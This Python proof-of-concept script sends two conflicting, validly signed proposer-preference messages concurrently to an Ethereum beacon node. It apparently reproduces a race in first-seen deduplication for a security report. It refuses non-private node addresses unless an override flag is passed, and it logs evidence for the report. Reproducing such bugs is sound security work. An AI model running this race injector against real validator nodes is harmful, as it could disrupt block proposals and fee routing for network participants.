#!/usr/bin/env python3
"""Bug 1 injector: concurrent conflicting SignedProposerPreferences.

WHAT IT DOES (on YOUR OWN Kurtosis devnet only):
  1. Reads spec/genesis/head + proposer duties from a beacon API.
  2. Picks a future proposal slot inside proposer lookahead whose validator
     key we can derive (default-mnemonic genesis validators), or uses
     --privkey-hex / --validator-index you supply.
  3. Builds A (fee 0xAA..) and B (fee 0xBB..): same dependent_root,
     proposal_slot, validator_index, target_gas_limit; both validly signed.
  4. CONTROL (sequential, slot S1): POST A, then POST B to the target node.
     Expected correct: A accepted, B ignored/rejected (first-seen).
  5. RACE (concurrent, many future slots): POST A and B simultaneously
     (barrier-released threads) to the SAME target node, and optionally
     A->node1 / B->node2 at the same instant (--mode split).
  6. Prints every HTTP status/body + timestamps as JSON lines for the report.

Injection path: POST /eth/v1/validator/proposer_preferences
(beacon-APIs #608; Prysm >= v7.1.5, Lighthouse Gloas builds). NOTE: the API
path may or may not go through the same gossip validation/cache code as
gossipsub delivery in a given client build -- if API injection does not
reproduce, use the gossipsub path described in README section 6. Record
which path produced the evidence; do not mix claims.

Safety: refuses non-localhost / non-private beacon URLs unless
--i-know-this-is-my-devnet is passed. Never run against public networks.
"""
import argparse
import ipaddress
import json
import sys
import threading
import time
import urllib.parse

import requests

from prefs_lib import sign_proposer_preferences, validator_privkey_from_mnemonic

FEE_A = bytes.fromhex("aa" * 20)
FEE_B = bytes.fromhex("bb" * 20)


def log(event, **kw):
    print(json.dumps({"ts": time.time(), "event": event, **kw}), flush=True)


def check_local(url, override):
    host = urllib.parse.urlparse(url).hostname or ""
    ok = host in ("localhost",) or host.endswith(".local")
    if not ok:
        try:
            ok = ipaddress.ip_address(host).is_private or \
                ipaddress.ip_address(host).is_loopback
        except ValueError:
            ok = False
    if not ok and not override:
        sys.exit(f"REFUSING non-local beacon URL {url!r}. "
                 "This PoC is for your own Kurtosis devnet only. "
                 "Pass --i-know-this-is-my-devnet only for your own devnet.")


def get_json(base, path):
    r = requests.get(base.rstrip("/") + path, timeout=10)
    r.raise_for_status()
    return r.json()


def post_prefs(base, payload):
    """POST one SignedProposerPreferences; return (status, body_text)."""
    r = requests.post(
        base.rstrip("/") + "/eth/v1/validator/proposer_preferences",
        json=[payload],  # beacon-APIs: array of SignedProposerPreferences
        headers={"Content-Type": "application/json",
                 "Eth-Consensus-Version": "gloas"},
        timeout=10)
    return r.status_code, r.text[:500]


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--beacon", required=True,
                    help="target beacon API, e.g. http://127.0.0.1:40001")
    ap.add_argument("--beacon2", default=None,
                    help="second beacon API for --mode split")
    ap.add_argument("--mode", choices=["same-node", "split"], default="same-node")
    ap.add_argument("--mnemonic", default=None,
                    help="devnet validator mnemonic (EIP-2334 derivation)")
    ap.add_argument("--privkey-hex", default=None,
                    help="BLS privkey hex for --validator-index (own devnet)")
    ap.add_argument("--validator-index", type=int, default=None)
    ap.add_argument("--trials", type=int, default=20,
                    help="race trials; each uses a distinct future slot if possible")
    ap.add_argument("--target-gas-limit", type=int, default=60_000_000)
    ap.add_argument("--i-know-this-is-my-devnet", action="store_true")
    args = ap.parse_args()

    check_local(args.beacon, args.i_know_this_is_my_devnet)
    if args.beacon2:
        check_local(args.beacon2, args.i_know_this_is_my_devnet)
    if args.mode == "split" and not args.beacon2:
        sys.exit("--mode split requires --beacon2")

    spec = get_json(args.beacon, "/eth/v1/config/spec")["data"]
    genesis = get_json(args.beacon, "/eth/v1/beacon/genesis")["data"]
    gvr = bytes.fromhex(genesis["genesis_validators_root"][2:])
    fork_version = bytes.fromhex(spec["GLOAS_FORK_VERSION"][2:])
    slots_per_epoch = int(spec.get("SLOTS_PER_EPOCH", 32))
    log("config", gloas_fork_version=spec["GLOAS_FORK_VERSION"],
        genesis_validators_root=genesis["genesis_validators_root"],
        slots_per_epoch=slots_per_epoch,
        preset_hint="minimal" if slots_per_epoch == 8 else "mainnet")

    head = get_json(args.beacon, "/eth/v1/beacon/headers/head")["data"]
    head_slot = int(head["header"]["message"]["slot"])
    head_epoch = head_slot // slots_per_epoch
    log("head", slot=head_slot, epoch=head_epoch,
        root=head["root"])

    # Proposer duties for current + next epoch (lookahead window).
    duties = []
    for epoch in (head_epoch, head_epoch + 1):
        try:
            d = get_json(args.beacon,
                         f"/eth/v1/validator/duties/proposer/{epoch}")
            duties += d["data"]
        except Exception as e:  # noqa: BLE001 - report and continue
            log("duties_error", epoch=epoch, error=str(e))
    future = [d for d in duties if int(d["slot"]) > head_slot + 1]
    if not future:
        sys.exit("No future proposer duties in lookahead; wait an epoch and retry.")
    log("duties", future_slots=[int(d["slot"]) for d in future])

    # dependent_root: shuffling dependent root for proposal epoch.
    # Approximation used by clients: block root at start of (epoch-1) boundary
    # state; exact value must match what gossip validation computes, else the
    # message is IGNOREd for the wrong reason. We fetch the duty's
    # dependent_root if the API provides it, else fall back to head root and
    # FLAG it -- verify against client logs (see README section 5).
    min_seed_lookahead = int(spec.get("MIN_SEED_LOOKAHEAD", 1))

    def dependent_root_for(duty):
        # Spec: get_shuffling_dependent_root(store, head, proposal_epoch):
        # dependent_slot = start_slot(epoch - MIN_SEED_LOOKAHEAD) - 1 (saturating);
        # root = latest block at-or-before dependent_slot on head chain.
        # NOTE: proposer-duties dependent_root is a DIFFERENT value; do not use it.
        slot = int(duty["slot"])
        epoch = slot // slots_per_epoch
        dep_slot = max(0, (epoch - min_seed_lookahead) * slots_per_epoch - 1)
        for s in range(dep_slot, max(-1, dep_slot - slots_per_epoch * 2), -1):
            try:
                h = get_json(args.beacon, f"/eth/v1/beacon/headers/{s}")["data"]
                return bytes.fromhex(h["root"][2:]), f"shuffling-dep-slot-{s}"
            except Exception:
                continue
        return bytes.fromhex(head["root"][2:]), "head-root-FALLBACK-verify-me"

    def privkey_for(validator_index):
        if args.privkey_hex:
            return int(args.privkey_hex, 16)
        if args.mnemonic:
            return validator_privkey_from_mnemonic(args.mnemonic, validator_index)
        sys.exit("Supply --mnemonic (devnet) or --privkey-hex. "
                 "See README section 4 for Kurtosis default mnemonic.")

    def build_pair(duty):
        slot = int(duty["slot"])
        vidx = int(duty["validator_index"])
        dep, dep_src = dependent_root_for(duty)
        priv = privkey_for(vidx)
        from py_ecc.bls import G2ProofOfPossession as bls
        derived_pub = "0x" + bls.SkToPk(priv).hex()
        if duty.get("pubkey") and derived_pub.lower() != duty["pubkey"].lower():
            # Genesis may shuffle validator order: search mnemonic indices 0..511 for duty pubkey.
            found=None
            for cand in range(512):
                cp=privkey_for(cand)
                if ("0x"+bls.SkToPk(cp).hex()).lower()==duty["pubkey"].lower():
                    found=(cand,cp); break
            if not found:
                sys.exit(f"Derived pubkey for validator {vidx} != duty pubkey and no match in mnemonic indices 0..511.")
            print(f"KEY MATCH: duty validator {vidx} = mnemonic index {found[0]}", flush=True)
            priv=found[1]
        a = sign_proposer_preferences(priv, dep, slot, vidx, FEE_A,
                                      args.target_gas_limit, fork_version, gvr)
        b = sign_proposer_preferences(priv, dep, slot, vidx, FEE_B,
                                      args.target_gas_limit, fork_version, gvr)
        return slot, vidx, dep_src, a, b

    # ---- CONTROL: sequential A then B on first future slot
    slot, vidx, dep_src, a, b = build_pair(future[0])
    log("control_start", slot=slot, validator_index=vidx, dependent_root_src=dep_src)
    log("control_A", status_body=post_prefs(args.beacon, a))
    time.sleep(1.0)
    log("control_B_after_A", status_body=post_prefs(args.beacon, b),
        expectation="ignored/rejected if first-seen works sequentially")

    # ---- RACE: concurrent A||B on remaining future slots, repeat per slot
    # NOTE: first-seen is per (slot, dependent_root): reusing a slot after a
    # preference was accepted cannot re-test the race. Each trial needs a
    # fresh slot; if duties run out, wait for next epoch and re-run.
    trials_done = 0
    for duty in future[1:1 + args.trials]:
        slot, vidx, dep_src, a, b = build_pair(duty)
        barrier = threading.Barrier(2)
        results = {}

        def fire(name, base, payload):
            barrier.wait()
            t0 = time.time()
            results[name] = (post_prefs(base, payload), t0)

        targets = [("A", args.beacon, a),
                   ("B", args.beacon if args.mode == "same-node" else args.beacon2, b)]
        threads = [threading.Thread(target=fire, args=t) for t in targets]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        trials_done += 1
        log("race_trial", trial=trials_done, slot=slot, validator_index=vidx,
            dependent_root_src=dep_src, mode=args.mode,
            A=results["A"], B=results["B"],
            both_http_2xx=all(200 <= results[k][0][0] < 300 for k in ("A", "B")))
        try:
            q = get_json(args.beacon,
                         f"/eth/v1/beacon/proposer_preferences?slot={slot}")
            log("query_after_race", slot=slot, response=str(q)[:800])
        except Exception as e:
            log("query_after_race_error", slot=slot, error=str(e))
    log("done", trials=trials_done,
        note="HTTP 2xx alone is NOT proof. Correlate with observer SSE events "
             "+ client logs: both fee_recipients accepted/propagated for same "
             "(slot, dependent_root) = bug; exactly one = correct.")


if __name__ == "__main__":
    main()
